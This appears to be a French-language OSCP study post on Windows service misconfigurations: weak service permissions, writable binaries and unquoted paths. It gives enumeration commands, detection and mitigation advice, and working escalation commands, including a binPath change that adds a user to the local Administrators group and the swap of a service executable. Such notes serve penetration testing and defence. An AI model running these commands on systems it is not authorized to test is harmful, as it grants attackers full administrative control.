---
lang: fr
title: "Services Windows : trois erreurs de configuration à distinguer"
permalink: /posts/windows-service-misconfigurations/
date: 2026-12-27 08:30:00 +0100
categories: [OSCP Notes, Privilege Escalation]
tags: [oscp, windows, privilege-escalation, services]
description: "Permissions du service, binaire modifiable et chemin sans guillemets : confirmer chaque cas, l'utiliser en lab et le corriger."
---

## Quand l'utiliser

Avec un compte standard sur une machine Windows, quand on peut agir sur un service qui tourne en `LocalSystem` ou avec un autre compte privilégié. WinPEAS signale souvent les trois cas ci-dessous côte à côte, mais ils ne demandent pas les mêmes droits.

## Commandes rapides

Lister les services avec leur compte et leur chemin :

```powershell
Get-CimInstance Win32_Service | Select-Object Name, StartName, State, StartMode, PathName
sc.exe qc VulnSvc
sc.exe sdshow VulnSvc
```

Vérifier ce que votre compte peut modifier, sur le service et sur son fichier :

```bat
accesschk.exe /accepteula -uwcqv %USERNAME% *
icacls "C:\Program Files\Vendor\service.exe"
```

## Comment ça marche

| Ce que vous pouvez modifier | Cas |
|---|---|
| La configuration du service (`SERVICE_CHANGE_CONFIG` ou `SERVICE_ALL_ACCESS`) | 1. Permissions du service trop larges |
| L'exécutable, ou son dossier | 2. Binaire modifiable |
| Un dossier placé plus tôt dans un chemin sans guillemets | 3. Chemin sans guillemets |

### 1. Permissions du service trop larges

Le gestionnaire de services lance ce que dit `binPath`, avec le compte du service. Notez d'abord la valeur d'origine, et remettez-la à la fin :

```bat
sc.exe qc VulnSvc
sc.exe config VulnSvc binPath= "cmd /c net localgroup Administrators labuser /add"
sc.exe stop VulnSvc
sc.exe start VulnSvc
net localgroup Administrators
sc.exe config VulnSvc binPath= "\"C:\Program Files\Vendor\service.exe\""
```

`sc.exe start` renvoie ici l'erreur 1053, et c'est attendu : la commande s'est exécutée, mais elle n'a pas répondu au gestionnaire comme un vrai service. Vérifiez le résultat, pas le message.

### 2. Binaire modifiable

La configuration est protégée mais pas le fichier. Le service doit d'abord être arrêté, car un exécutable en cours d'utilisation est verrouillé :

```bat
sc.exe stop VulnSvc
copy "C:\Program Files\Vendor\service.exe" C:\Windows\Temp\service.bak
copy /Y C:\Windows\Temp\test.exe "C:\Program Files\Vendor\service.exe"
sc.exe start VulnSvc
```

Si seul le dossier est modifiable, le même résultat peut venir d'une DLL que le programme y cherche sans la trouver. Process Monitor, sur une copie du programme dans votre lab, montre laquelle.

### 3. Chemin sans guillemets

Pour `C:\Program Files\Vendor App\service.exe` sans guillemets, Windows essaie dans cet ordre :

1. `C:\Program.exe`
2. `C:\Program Files\Vendor.exe`
3. `C:\Program Files\Vendor App\service.exe`

Il faut donc pouvoir écrire dans `C:\` ou dans `C:\Program Files\`, et **pas** dans `Vendor App` : un fichier déposé là n'est jamais essayé par ce mécanisme. Un utilisateur standard n'a par défaut aucun de ces deux droits, c'est pourquoi la plupart de ces signalements ne mènent à rien. Le cas devient réel quand le logiciel est installé dans un dossier à part, aux permissions trop larges.

```powershell
Get-CimInstance Win32_Service |
  Where-Object { $_.PathName -notmatch '^"' -and $_.PathName -match '^[^"]* [^"]*\.exe' -and $_.PathName -notmatch '^C:\\Windows' } |
  Select-Object Name, StartName, StartMode, PathName
```

## Erreurs fréquentes

- **`sc` au lieu de `sc.exe` dans Windows PowerShell.** `sc` y est un alias de `Set-Content`.
- **Pas d'espace après `binPath=`.** L'espace fait partie de la syntaxe.
- **Aucun moyen de relancer le service.** Changer la configuration ne suffit pas : vérifiez les droits de démarrage et d'arrêt, ou si le service démarre avec la machine.
- **Ne pas restaurer.** Remettez le chemin ou le fichier d'origine et notez la modification dans le rapport.

## Détection et atténuation

- Réserver `SERVICE_CHANGE_CONFIG`, `WRITE_DAC` et `WRITE_OWNER` aux administrateurs.
- Installer les logiciels dans des dossiers que les utilisateurs standards ne peuvent pas modifier, et mettre chaque chemin de service entre guillemets.
- Faire tourner les services avec un compte virtuel ou un gMSA plutôt qu'en `LocalSystem` quand c'est possible.
- Surveiller les changements d'`ImagePath` sous `HKLM\SYSTEM\CurrentControlSet\Services` (événement Sysmon 13), et les services qui lancent `cmd.exe`.

## Références

- [sc.exe config (Microsoft)](https://learn.microsoft.com/windows-server/administration/windows-commands/sc-config)
- [AccessChk (Sysinternals)](https://learn.microsoft.com/sysinternals/downloads/accesschk)
- [MITRE ATT&CK T1574 : Hijack Execution Flow](https://attack.mitre.org/techniques/T1574/)
